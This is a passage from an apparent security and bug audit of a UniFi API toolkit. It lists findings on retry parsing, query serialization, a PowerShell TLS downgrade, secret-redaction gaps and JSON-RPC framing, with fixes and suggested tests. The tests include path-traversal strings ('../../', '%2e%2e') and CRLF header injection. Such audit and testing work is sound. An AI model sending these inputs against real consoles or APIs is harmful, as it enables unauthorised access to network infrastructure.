  1. `parse_retry_after("nan")` and `parse_retry_after("inf")` return `60.0` (`MAX_RETRY_AFTER_S`) instead of `None`.
  2. `parsedate_to_datetime(raw)` on a timezone-naive HTTP-date produces a naive `datetime` (`tzinfo=None`), whose `.timestamp()` assumes host local timezone rather than UTC/GMT (RFC 9110 §5.6.7), causing up to 60s stalls per retry on non-UTC hosts.
  3. When `Retry-After: 0` or an HTTP-date is slightly in the past (`delay == 0.0`), `UniFiClient` sleeps `0.0s` with **zero jitter**, firing immediate back-to-back retries — and retries `429` even on mutating `POST`/`PATCH`/`DELETE` verbs when `allow_writes=True`.
  4. `except urllib.error.HTTPError as exc:` in both `client.py:191` and `openapi.py:208` never closes `exc` (`with exc:` / `exc.close()`), leaking the underlying TLS socket until GC on every 4xx/5xx response.
- **Fix:** Check `math.isfinite(delay)` (or `raw.isdigit()` per RFC 9110 `delay-seconds`), attach `timezone.utc` when `dt.tzinfo is None`, add a small positive floor + jitter (`max(0.25, retry_after) + random.uniform(0.0, 0.25)`), restrict automatic retries to idempotent/read-only requests (`is_read_only_request(verb, norm_path)`), and wrap `HTTPError` handling in `try: ... finally: exc.close()`.
- **Test to Add:** Unit tests for `parse_retry_after("nan") is None`, `parse_retry_after("inf") is None`, naive GMT date parsing independent of local timezone, jitter/floor on `Retry-After: 0`, no retry on mutating `POST` `429`, and `exc.close()` called on `HTTPError`.

#### `M-04`: Query Parameter Serialization (`hostIds[]`, Lists, Booleans, Pre-Existing `?`) Corrupts URLs in `UniFiClient`
- **Location:** [src/unifiui/client.py:267-278](../../src/unifiui/client.py#L267-L278), [src/unifiui/client.py:417-434](../../src/unifiui/client.py#L417-L434)
- **Impact / Failure Scenario:**
  - `_build_url` converts every `params` value via `str(v)` without `doseq=True`: passing `params={"hostIds[]": ["h1", "h2"], "active": True}` (via library or MCP `unifi_execute`) serializes Python `repr` strings `?hostIds%5B%5D=%5B%27h1%27%2C+%27h2%27%5D&active=True`.
  - `list_devices` joins `host_ids` with commas into a single value (`hostIds%5B%5D=h1%2Ch2`) rather than repeated `hostIds[]=h1&hostIds[]=h2` parameters (and iterates character-by-character if a single `str` is passed).
  - If `path` already contains `?` (e.g., `paginate_next_token("/v1/hosts?pageSize=10")`), `_build_url` appends a second `?` (`?pageSize=10?nextToken=...`).
- **Fix:** Support sequences (`list`/`tuple`, excluding `str`/`bytes`) via `doseq=True`, serialize `bool` as `"true"`/`"false"`, reject single `str` for `host_ids` (or normalize), pass `[validate_identifier(h, "host_id") for h in host_ids]` as a list to `params["hostIds[]"]`, and join with `"&"` if `"?" in norm_path` (or reject `?` inside `path`).
- **Test to Add:** Assert `_build_url("/v1/devices", {"hostIds[]": ["h1", "h2"], "active": True})` produces `.../v1/devices?hostIds%5B%5D=h1&hostIds%5B%5D=h2&active=true`.

#### `M-05`: `powershell.ps1` Process-Wide TLS 1.3 Downgrade, Missing Input Validation on `$ConsoleId`/`$Site`/`$SubPath`, and Multi-Header `$csrf` Coercion
- **Location:** [scripts/snippets/powershell.ps1:6](../../scripts/snippets/powershell.ps1#L6), [scripts/snippets/powershell.ps1:56-68](../../scripts/snippets/powershell.ps1#L56-L68), [scripts/snippets/powershell.ps1:91-111](../../scripts/snippets/powershell.ps1#L91-L111)
- **Impact / Failure Scenario:**
  1. Line 6 overwrites `[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12`, **disabling `Tls13` and `SystemDefault`** across the entire PowerShell session (verified on Windows 11 PowerShell 5.1 where `Tls13` is available).
  2. `Invoke-UniFiCloudConnectorGet` does not validate `$ConsoleId` (`../../` or `?` traverses `/consoles/`), and `$cleanSub -match '\.\.'` misses empty subpaths, `.` / `a//b`, and `%2e%2e` while falsely rejecting valid filenames containing `..` (e.g., `floor..plan.png`). `Invoke-UniFiLegacyGet` validates neither `$Site` nor `$SubPath`.
  3. On PowerShell 7+ (header says `5.1+`), duplicate `X-CSRF-Token` response headers coerce via `[string]$csrf` into space-joined `"tok1 tok2"`. Also `powershell.ps1` lacks `Get-UniFiIspMetrics` and local Network Integration helpers present in `curl.sh`.
- **Fix:**
  - Use `[Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor [Net.SecurityProtocolType]::Tls12`.
  - Validate `$ConsoleId` and `$Site` against `'^[A-Za-z0-9._:@-]+$'`, validate `$SubPath` segment-by-segment (including rejecting `%2e`/`%2f`/`%5c` and control chars), extract `$csrf = @($loginResp.Headers['X-CSRF-Token'])[-1]`, and add `Get-UniFiIspMetrics` + `Get-UniFiLocalNetworkSites`.
- **Test to Add:** Add a PowerShell 5.1 execution step in CI that dot-sources `powershell.ps1`, verifies `Tls13` is preserved in `SecurityProtocol`, and asserts traversal inputs throw on `Invoke-UniFiCloudConnectorGet` and `Invoke-UniFiLegacyGet`.

#### `M-06`: `pyproject.toml` `[project.scripts]` vs `[tool.uv] package = false` Contradiction Breaks `unifiui` Entrypoint and Package Imports
- **Location:** [pyproject.toml:9-13](../../pyproject.toml#L9-L13)
- **Impact / Failure Scenario:** `pyproject.toml` defines `[project.scripts] unifiui = "unifiui.cli:main"` alongside `[tool.uv] package = false` (and no `[build-system]`). Under `uv`, `package = false` skips building/installing the local package, so `uv run --offline unifiui --help` fails with `error: Failed to spawn: unifiui` and `uv run --offline python -c "import unifiui"` fails with `ModuleNotFoundError`.
- **Fix:** Remove the dead `[project.scripts]` section if keeping `package = false` (relying explicitly on `scripts/unifiui.py` for zero-build-wheel `uv run --offline` portability), or configure a wheel-free stdlib editable install if console script generation is desired.
- **Test to Add:** Assert `pyproject.toml` either does not declare `[project.scripts]` when `tool.uv.package == false` or verify the declared console script executes offline in CI.

#### `M-07`: JSON-RPC 2.0 / MCP Protocol & Output-Cap Defects (`_serialize_bounded` ~2x Limit Blowup, `_clamp_float(NaN)`, Request-with-ID Dropped on `notifications/*`, Missing `"jsonrpc": "2.0"` Validation)
- **Location:** [src/unifiui/mcp_server.py:69-75](../../src/unifiui/mcp_server.py#L69-L75), [src/unifiui/mcp_server.py:108-120](../../src/unifiui/mcp_server.py#L108-L120), [src/unifiui/mcp_server.py:680-741](../../src/unifiui/mcp_server.py#L680-L741)
- **Impact / Failure Scenario:**
  1. **Output cap exceeded by ~2x ([lines 108-120](../../src/unifiui/mcp_server.py#L108-L120)):** When `len(text) > MAX_OUTPUT_CHARS` (`60,000`), `_serialize_bounded` slices `text[:59500]` into `envelope["preview"]` and re-serializes `envelope` via `json.dumps`, JSON-escaping every `"` and `\n` in `preview` so the returned string balloons to **116,331 chars** (verified in [artifacts/verify_audit.py](./artifacts/verify_audit.py)) — nearly double `MAX_OUTPUT_CHARS`.
  2. **`NaN` timeout clamping ([lines 69-75](../../src/unifiui/mcp_server.py#L69-L75)):** `_clamp_float(float("nan"), 25.0, 1.0, 60.0)` returns `60.0` instead of raising `ValueError`.
  3. **JSON-RPC 2.0 framing gaps ([lines 680-705](../../src/unifiui/mcp_server.py#L680-L705)):**
     - Line 703 (`if is_notification or method.startswith("notifications/"): return None`) silently drops messages that **include an `"id"`** if `method` begins with `"notifications/"`, hanging compliant JSON-RPC clients waiting for a response to that request ID.
     - `message.get("jsonrpc") == "2.0"` is never validated, invalid `"id"` types (`dict`/`list`/`bool`) are echoed instead of rejected with `-32600` (`id: None`), and JSON-RPC batch arrays (`[...]`) are not handled even when negotiating MCP `2025-03-26`.
- **Fix:** Trim `preview` iteratively until `len(out) <= limit`, check `math.isfinite(val)` in `_clamp_float`, only suppress responses when `"id" not in message`, validate `message.get("jsonrpc") == "2.0"` and `id` type (`str | int | float | None`, not `bool`), and support non-empty JSON-RPC batch lists when negotiated under `2025-03-26`.
- **Test to Add:** Assert `len(_serialize_bounded(quote_heavy_payload, limit=60000)) <= 60000`; test `{"jsonrpc": "1.0", ...}` → `-32600`, `{"jsonrpc": "2.0", "id": 9, "method": "notifications/foo"}` → `-32601`, and `timeout_seconds=float("nan")` → tool error.

#### `M-08`: AI ↔ Human CLI Parity & Redaction Gaps (`run_request` Unredacted Output, `run_search --detail` Silent Drop, `run_webhook_verify` Ignoring `.env`, `summarize_inventory` Crash on JSON `null`)
- **Location:** [src/unifiui/cli.py:26-27](../../src/unifiui/cli.py#L26-L27), [src/unifiui/cli.py:60](../../src/unifiui/cli.py#L60), [src/unifiui/cli.py:467-480](../../src/unifiui/cli.py#L467-L480), [src/unifiui/cli.py:532-539](../../src/unifiui/cli.py#L532-L539), [src/unifiui/cli.py:542-565](../../src/unifiui/cli.py#L542-L565)
- **Impact / Failure Scenario:**
  1. **Unredacted human CLI output ([src/unifiui/cli.py:537-538](../../src/unifiui/cli.py#L537-L538)):** `run_request` calls private `server._run_execute()` directly and prints `json.dumps(payload, indent=2)` **without** calling `redact_secret(..., server._all_secrets())` (unlike MCP `call_tool`).
  2. **Silent `--detail` & `spec_errors` drop ([src/unifiui/cli.py:469-477](../../src/unifiui/cli.py#L469-L477)):** In `run_search` default `--format table`, operations larger than `MAX_DETAIL_CHARS` (`16,000` chars) store `"operation_detail_preview"` instead of `"operation_detail"`, so `if args.detail and "operation_detail" in rec:` silently prints nothing; `payload["spec_errors"]` is also omitted in table mode.
  3. **`run_webhook_verify` ignores `.env` ([src/unifiui/cli.py:542-556](../../src/unifiui/cli.py#L542-L556)):** Unlike every other CLI command, `run_webhook_verify` lacks `--env-file` and never loads `.env`, failing when `UNIFI_ACCESS_WEBHOOK_SECRET` is stored in `.env`.
  4. **Crash on JSON `null` & malformed CLI files ([src/unifiui/cli.py:27, 60, 397, 533](../../src/unifiui/cli.py#L60)):** `reported.get("hardware", {}).get("shortname")` throws `AttributeError` when `"hardware": null` in JSON (verified in [artifacts/verify_audit3.py](./artifacts/verify_audit3.py)); missing/invalid `--offline-fixture`, `--body-file`, or `--params-json` throw raw `OSError`/`JSONDecodeError` tracebacks instead of `UniFiError`.
- **Fix:** Expose public `server.search(...)` / `server.execute(...)` methods applying `redact_secret`, print `operation_detail_preview` and `spec_errors` in `run_search` table mode, add `--env-file` to `run_webhook_verify`, guard `(reported.get("hardware") or {})` when `isinstance(..., dict)`, and wrap fixture/JSON argument parsing errors into `UniFiError`.
- **Test to Add:** Test `summarize_inventory` with `"hardware": None`, `run_search --detail --format table` with a `>16KB` operation schema, `run_request` secret redaction on echoed payload values, and `run_webhook_verify --env-file`.

---

### Low

#### `L-01`: `.env` Parser Silently Drops First Key on UTF-8 BOM and Retains Inline Comments
- **Location:** [src/unifiui/config.py:23-38](../../src/unifiui/config.py#L23-L38), [src/unifiui/config.py:98-100](../../src/unifiui/config.py#L98-L100)
- **Impact / Failure Scenario:** Reading `.env` with `encoding="utf-8"` instead of `"utf-8-sig"` leaves `\ufeff` attached to line 1's key on BOM-prefixed Windows `.env` files (e.g., created with PowerShell 5.1 `Set-Content -Encoding UTF8`), failing `ch.isalnum()` and silently dropping line 1 (verified in [artifacts/verify_audit3.py](./artifacts/verify_audit3.py)). Unquoted inline comments (`UNIFI_API_CHANNEL=v1 # stable`) and quoted values with trailing comments (`UNIFI_API_KEY="abc" # viewer`) retain `# ...` (and quotes) inside the value, and invalid `UNIFI_API_CHANNEL` values silently coerce to `"v1"`.
- **Fix:** Read `.env` with `encoding="utf-8-sig"`, strip unquoted ` #...` comments and trailing `#...` after closing quotes, and raise `InvalidTargetError` (or surface a config warning) on unsupported `UNIFI_API_CHANNEL` values.
- **Test to Add:** Parse a `.env` file beginning with `\xef\xbb\xbfUNIFI_API_KEY=k` and lines with `# inline` comments (`unquoted` and `"quoted" # comment`).

#### `L-02`: `protect_ws.py` Quiet-Stream Blocking (`--duration 5` Blocks 30s) and `--duration 0` / `--max-events 0` Off-by-One Bugs
- **Location:** [src/unifiui/protect_ws.py:108-122](../../src/unifiui/protect_ws.py#L108-L122), [src/unifiui/protect_ws.py:167-173](../../src/unifiui/protect_ws.py#L167-L173), [src/unifiui/protect_ws.py:214-245](../../src/unifiui/protect_ws.py#L214-L245)
- **Impact / Failure Scenario:** `sock.settimeout(timeout_seconds)` stays fixed at `30.0s` instead of clamping to `deadline - time.monotonic()`, so `--duration 5` blocks for 30s on an idle stream. Furthermore, `duration_seconds=0` evaluates `if duration_seconds:` as `False` (`deadline = None`, running forever), and `max_events=0` yields 1 event before checking `count >= max_events` (verified in [artifacts/verify_audit3.py](./artifacts/verify_audit3.py)).
- **Fix:** Check `if max_events is not None and max_events <= 0: return`, compute `deadline = (time.monotonic() + max(0.0, duration_seconds)) if duration_seconds is not None else None`, and before each frame read update `sock.settimeout(min(timeout_seconds, max(0.05, deadline - time.monotonic())))`.
- **Test to Add:** Assert `list(iter_events_from_fixture(p, max_events=0)) == []` and a quiet loopback WebSocket with `duration_seconds=0.2, timeout_seconds=30.0` exits in `< 1.0s`.

#### `L-03`: Secret Redaction Prefix-Tearing, Unredacted `UniFiAPIError.code`/`trace_id`, and Regex `$` vs `\Z` Anchoring
- **Location:** [src/unifiui/client.py:23-24](../../src/unifiui/client.py#L23-L24), [src/unifiui/client.py:72-78](../../src/unifiui/client.py#L72-L78), [src/unifiui/client.py:354-360](../../src/unifiui/client.py#L354-L360)
- **Impact / Failure Scenario:** `redact_secret` iterates secrets in tuple order rather than longest-first (`("abc", "abcdef")` turns `"abcdef"` into `"[REDACTED]def"`, leaking suffix `"def"`) and misses URL-encoded (`urllib.parse.quote(s, safe="")`) or JSON-escaped (`json.dumps(s)[1:-1]`) forms. `_parse_error` leaves `UniFiAPIError.code` and `trace_id` unredacted, and `_READ_ONLY_POST_PATTERN` / `_IDENTIFIER_PATTERN` end with `$` (which matches before a trailing `\n` in Python `re`) rather than `\Z`.
- **Fix:** Deduplicate and sort candidate secrets (including URL-encoded and JSON-escaped variants of non-trivial secrets) by `len` descending before replacing; redact `code` and `trace_id` in `_parse_error`; replace `$` with `\Z` in security regexes.
- **Test to Add:** Assert `redact_secret("key=abcdef&u=a%2Bb", ("abc", "abcdef", "a+b")) == "key=[REDACTED]&u=[REDACTED]"` and `is_read_only_request("POST", "/v1/isp-metrics/1h/query\n") is False`.

#### `L-04`: Unanchored `_SEMVER_RE.search` Misclassifies Old UniFi OS Builds Containing Secondary Version Numbers, and HTML CSP Omits `base-uri` / `form-action`
- **Location:** [src/unifiui/audit.py:14-24](../../src/unifiui/audit.py#L14-L24), [src/unifiui/audit.py:367](../../src/unifiui/audit.py#L367)
- **Impact / Failure Scenario:** `_SEMVER_RE = re.compile(r"(\d+)\.(\d+)\.(\d+)")` with `.search()` matches anywhere in `raw`: `"UniFi OS 4.0 (kernel 6.6.20)"` matches `(6, 6, 20)` and falsely reports `healthy` (`>= 5.0.3`), while 2-part `"5.1"` fails to match and reports `unknown`. In `render_audit_html`, `<meta http-equiv="Content-Security-Policy">` omits `base-uri 'none'; form-action 'none';` (not covered by `default-src 'none'`).
- **Fix:** Anchor semver parsing to the leading product version (`re.match(r"^\s*(?:unifi\s+os\s+)?v?(\d+)\.(\d+)(?:\.(\d+))?(?:\b|[-+])", raw, re.I)`), and extend CSP to `"default-src 'none'; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none';"`.
- **Test to Add:** Test `_parse_version_tuple("UniFi OS 4.0 (linux 6.6.20)")` does not return `(6, 6, 20)` and verify `base-uri 'none'` in rendered HTML.

#### `L-05`: CI Mutable Action Tags and Missing Shell/PowerShell/Encoding Execution Gates
- **Location:** [.github/workflows/ci.yml:16-63](../../.github/workflows/ci.yml#L16-L63)
- **Impact / Failure Scenario:** `actions/checkout@v7.0.1` and `astral-sh/setup-uv@v10.4.2` are referenced by mutable Git tags instead of full commit SHA digests. Furthermore, CI only AST-parses `powershell.ps1` (never executes its functions), runs `sh -n` without `shellcheck` or macOS/BSD `sed` testing, runs Python under runner defaults that mask stock Windows `cp1252` crashes (`H-05`), and does not verify `python -m compileall` or `pyproject.toml` script entrypoints (`M-06`).
- **Fix:** Pin GitHub Actions to full commit SHAs with version comments, add a `shellcheck` step on `scripts/snippets/*.sh`, add functional PowerShell 5.1 tests for `powershell.ps1`, and run a subprocess test explicitly stripping `PYTHONUTF8` (`PYTHONIOENCODING=cp1252`) on `windows-latest`.
- **Test to Add:** CI job steps running `shellcheck`, PowerShell function assertions, and `cp1252` stdio verification.

---

### Nit

#### `N-01`: Doc/Skill Drift (`WS /v1/subscribe/events` Double-`/v1`, Missing `InnerSpace` in Discovery Descriptions, Unused Python `UNIFI_LEGACY_*` Config Fields, Silent `paginate=True` Ignore, and Missing `LICENSE`)
- **Location:** [skills/unifi-app-apis/SKILL.md:3-6](../../skills/unifi-app-apis/SKILL.md#L3-L6), [skills/unifi-app-apis/SKILL.md:16](../../skills/unifi-app-apis/SKILL.md#L16), [knowledge/cloud-connector.md:48](../../knowledge/cloud-connector.md#L48), [plugin.json:6](../../plugin.json#L6), [src/unifiui/config.py:57-59](../../src/unifiui/config.py#L57-L59), [src/unifiui/mcp_server.py:506](../../src/unifiui/mcp_server.py#L506)
- **Impact / Failure Scenario:**
  - `skills/unifi-app-apis/SKILL.md:16` and `knowledge/cloud-connector.md:48` write `WS /v1/subscribe/events` under `/proxy/protect/integration/v1/...` (relative path is `/subscribe/events`, as implemented in `protect_ws.py:30`).
  - `InnerSpace` is omitted from `skills/unifi-app-apis/SKILL.md` frontmatter `description` and `plugin.json` `description`, preventing progressive-disclosure skill matching when users ask about InnerSpace floor plans.
  - `UNIFI_LEGACY_USER` / `UNIFI_LEGACY_PASS` / `UNIFI_LEGACY_SITE` are loaded into Python `UniFiConfig` (`config.py:57-59`) and reported in `unifi_health_check.py`, yet no Python module implements legacy auth (and `curl.sh`/`powershell.ps1` do not load `.env`).
  - Passing `paginate=True` with non-`GET` or non-`site_manager` surfaces in `unifi_execute` (`mcp_server.py:506`) is silently ignored rather than returning an input error; also `surface="site_manager"` is the undocumented path for `Mobility` (`/v1/mobility/...`).
  - The repository has no top-level `LICENSE` file (and no `license` key in `pyproject.toml`).
- **Fix:** Align `WS /subscribe/events` prose, add `InnerSpace` to `unifi-app-apis` and `plugin.json` descriptions, document `surface="site_manager"` for `/v1/mobility/...`, reject `paginate=True` when `surface != "site_manager"` or `method != "GET"`, clarify in `.env.example` / `unifi_health_check` that `UNIFI_LEGACY_*` must be exported into shell env for `curl.sh`/`powershell.ps1`, and add an explicit `LICENSE` file.
- **Test to Add:** Assert `test_skills_frontmatter` verifies strictly `{"name", "description"}` frontmatter keys and `unifi_execute` returns an error when `paginate=True` is combined with `surface="cloud_connector"`.

---

## 3. Top 5 Fix Order

1. **Lock down `.env` loading & base URL allowlisting (`C-01`, `L-01`):** Stop mutating global `os.environ` with non-`UNIFI_*` keys, stop auto-loading CWD `.env` inside `unifi_mcp_server.py`, allowlist `UNIFI_API_BASE_URL` hosts by default, and switch `.env` reads to `utf-8-sig`.
2. **Disable cross-origin / scheme-downgrade redirects (`C-02`):** Install a custom `HTTPRedirectHandler` in `_build_urllib_transport` (blocking credential-leaking redirects) and `fetch_openapi_spec` (re-validating every redirect hop against `validate_spec_url`), and close `HTTPError` sockets (`M-03`).
3. **Harden URL/path/TLS & webhook boundary checks (`H-01`, `H-02`, `H-03`):** Reject percent-encoded traversal (`%2e`, `%2f`, `%5c`) across `validate_proxy_subpath`, `_resolve_relative_path`, and `UniFiClient.request`; strip trailing `.` and block apex `ui.com` when `insecure=True`; enforce ASCII-hex / ASCII-digit validation and multi-`v1=` support in `verify_access_webhook_signature`.
4. **Fix MCP stdio resilience & `UNKNOWN != HEALTHY` audit correctness (`H-05`, `H-04`, `M-07`):** Reconfigure `stdin`/`stdout` to UTF-8 on Windows, catch non-`UniFiError` exceptions (`TimeoutError`, `SSLError`, `FileNotFoundError`, `UnicodeDecodeError`) cleanly, enforce true `<= MAX_OUTPUT_CHARS` truncation, and fix `NaN`, `bool`, `status: 0`, and non-list `data` handling in `audit_inventory`.
5. **Repair `protect_ws.py`, shell redaction/portability, and skill command paths (`H-06`, `H-07`, `M-01`, `M-02`):** Block CRLF in WS handshakes, preserve partial frame bytes across timeouts, track binary fragmentation state, replace non-POSIX `sed -E '.../gi'` and global `trap`/`set -eu` in shell snippets, fix `../../scripts/...` commands in `SKILL.md`, and fix `openapi.py`'s whitespace-summary `IndexError`.

---

## 4. Test Coverage Blind Spots

- **Real `_build_urllib_transport` & `fetch_openapi_spec` network stack:** Every unit test in [tests/test_client.py](../../tests/test_client.py) and [tests/test_mcp_server.py](../../tests/test_mcp_server.py) injects `FakeTransport` / `_StubTransport`; **zero tests** exercise `_build_urllib_transport` or `fetch_openapi_spec` against a local loopback `http.server` (missing HTTP `301`/`302`/`307` redirects, `max_response_bytes` enforcement, `HTTPError` socket cleanup, `ca_bundle` errors, and mid-body `TimeoutError`).
- **Live WebSocket handshake & streaming loop (`stream_protect_events`):** [tests/test_extras.py:84-112](../../tests/test_extras.py#L84-L112) tests only URL formatting, `compute_ws_accept`, `BytesIO` single-frame roundtrips, and fixture playback — `stream_protect_events` (`protect_ws.py:125-252`, >50% of the module) has **zero test coverage**.
- **Stock Windows `cp1252` stdio encoding:** Subprocess tests inherit `PYTHONUTF8=1` from the developer/CI environment, masking `UnicodeEncodeError` crashes on standard Windows Python setups.
- **Adversarial input encodings:** Zero tests for percent-encoded path traversal (`%2e%2e`, `%2f`, `%5c`), trailing-dot FQDNs (`api.ui.com.`), apex `ui.com`, CRLF header injection, UTF-8 BOM `.env` files, or UTF-16 `.json`/`.md` files in `unifi_search`.
- **IEEE 754 & Python type pitfalls:** Zero tests for `NaN` / `Infinity` in `parse_retry_after`, `_clamp_float`, `verify_access_webhook_signature`, or `audit_inventory`, nor `bool`-as-`int` (`True`/`False`) or falsy integer `0` (`{"status": 0}`) in `audit_inventory`.
- **Webhook verifier fuzzing:** Zero tests for non-ASCII headers (`sha256=é`), Unicode digits (`t=²`, `t=١٢٣`), `tolerance_seconds=0`, or rotated multi-`v1=` headers.
- **Shell & PowerShell runtime behavior:** `powershell.ps1`, `curl.sh`, and `ssh_diagnostics.sh` have zero functional tests (`ci.yml` only checks syntax via `Parser::ParseFile` and `sh -n`).

---

## 5. What Checked Out

- **Zero third-party runtime dependencies (Repo Invariant #1):** [pyproject.toml](../../pyproject.toml), [uv.lock](../../uv.lock), and all imports across [src/unifiui/](../../src/unifiui/) and [scripts/](../../scripts/) use strictly Python 3.11+ standard library modules; all 39 existing unit tests pass offline in ~2.2s.
- **MCP credential argument rejection & dual-lock core logic:** `_reject_unknown_args` ([src/unifiui/mcp_server.py:284-288](../../src/unifiui/mcp_server.py#L284-L288)) strictly rejects unexpected/credential tool arguments (`additionalProperties: false` matches runtime checks), and `effective_allow_writes = self.allow_writes_env and confirm_write` enforces dual-lock gating cleanly across all four surfaces when `.env` poisoning (`C-01`) is absent.
- **`unifi_search` symlink confinement:** `_safe_within` ([src/unifiui/mcp_server.py:100-105](../../src/unifiui/mcp_server.py#L100-L105)) resolves both `base` and `candidate` via `Path.resolve().relative_to(...)`, preventing symlink escapes out of `openapi_dir` and `knowledge_dir`.
- **Pagination cycle & bound protection:** `paginate_next_token` ([src/unifiui/client.py:362-396](../../src/unifiui/client.py#L362-L396)) tracks `seen_tokens` and enforces `max_pages`, preventing infinite pagination loops.
- **HTML XSS escaping:** `render_audit_html` ([src/unifiui/audit.py:344-406](../../src/unifiui/audit.py#L344-L406)) escapes every interpolated value with `html.escape(..., quote=True)`, uses double-quoted HTML attributes, embeds zero JavaScript, and emits no BOM across any tracked repository file.
- **Antigravity plugin, rules, skills, logo, and attribution compliance:** [plugin.json](../../plugin.json) uses only documented manifest fields with lowercase kebab-case `name` and 3 `suggestedPrompts`; [assets/logo.svg](../../assets/logo.svg) is a valid `128x128` square transparent-background SVG with ~12.5% margin; [rules/AGENTS.md](../../rules/AGENTS.md) is frontmatter-free and concise; [.agents/skills.json](../../.agents/skills.json) and all five `skills/*/SKILL.md` frontmatter names match directory names; all Markdown relative links resolve; zero secrets are committed; and attribution copy complies with all naming rules.

---

## 6. Unverified / Assumptions

- **Live Ubiquiti API & firmware wire behavior (Unverified):** Per read-only offline operating rules, no live requests were sent to `api.ui.com` or UniFi OS hardware. Exact upstream URL-decoding normalization on Cloud Connector (`H-01`), exact `hostIds[]` array parsing behavior on `GET /v1/devices` (`M-04`), whether UniFi Protect `/proxy/protect/integration/v1/subscribe/events` ever emits binary WebSocket frames vs pure JSON text frames (`H-06`), and the exact signing header format emitted by specific UniFi Access firmware versions (`webhook.py:1-9`) require confirmation against live UniFi OS >= 5.0.3 hardware and live `developer.ui.com` OpenAPI schemas.
- **Live Talk, Connect, Mobility, and Carrier Fabric endpoint schemas (Unverified):** As noted in [knowledge/api-changelog-and-sources.md:20-23](../../knowledge/api-changelog-and-sources.md#L20-L23), Talk and Connect `integration/v1` route availability and exact Mobility/Carrier Fabric sub-routes were not verified against live OpenAPI specs.
- **GitHub-hosted runner SHA-256 Git checkout behavior (Unverified):** While `git config extensions.objectFormat` on this local repository is confirmed `sha256` and `actions/checkout@v7.0.1` / `astral-sh/setup-uv@v10.4.2` are valid 2026 release tags, end-to-end GitHub Actions execution against a remote SHA-256 GitHub repository was not triggered during this offline audit.
